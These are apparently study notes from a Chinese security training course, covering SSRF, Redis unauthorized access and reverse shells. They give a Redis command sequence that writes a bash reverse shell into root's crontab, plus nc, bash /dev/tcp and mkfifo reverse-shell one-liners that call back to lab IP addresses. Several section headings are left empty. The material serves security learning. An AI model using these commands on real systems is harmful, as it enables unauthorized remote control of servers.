# ssrf,redis,反弹shell

天融信实训

# ssrf服务端请求伪造

其形成的原因大都是由于服务端**提供了从其他服务器应用获取数据的功能**,但又没有对目标地址做严格过滤与限制导致攻击者可以传入任意的地址来让后端服务器对其发起请求,并返回对该目标地址请求的数据  
![](../assets/1784337610203-13ec99b4-8655-4ff3-bc1-974e7708.png)

## curl函数

  

## file_get_content

# redis

键值对数据库，在内存中，mysql在硬盘中

可理解为数据库的cache，请求先查找redis(内存)，若没找到，接着查找mysql(硬盘)

  

#先备份配置文件

cp redis.conf redis.conf.bak

Vim redis.conf

# 修改如下两个配置

bind 0.0.0.0#允许访问的地址，默认是127.0.0.1，会导致只能在本地访问。修改为0.0.0.0则可以在任意IP访问，生产环境不要设置为0.0.0.0

daemonize yes#守护进程，修改为yes后即可后台运行

#设置后访问Redis必须输入密码

#注意:这个密码不用配置，要的就是没有密码直接可以连接redis服务，这就是未授权访问漏洞

#requirepass 123456

```
set shell "\n\n* * * * * /bin/bash -i >& /dev/tcp/192.168.19.128/4444 0>&1\n\n"
```

config set dir /var/spool/cron

config set dbfi1ename root #必须是某个用户的名称，因为定时任务的文件名称是根据用户名称来的，可以是root用户的名称

save #保存，会将redis中的数据保存到指定的目录和dbfilename指定的文件中去

# 反弹shell

![](../assets/1784357687714-3f3d31e7-5aed-49c9-8ae-f413257a.png)

## nc反弹

```
nc -e /bin/bash  192.168.164.151 4444
```

  

攻击机（监听端）执行监听端口命令，靶机（执行端）执行恶意代码反弹到攻击机（监听端），攻击机可以执行命令

## bash反弹

```
bash -i >& /dev/tcp/192.168.164.151/4444 0>&1
```

## rm反弹

```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.164.151 4444 >/tmp/f
```

  

# shell是什么

  

# gopher
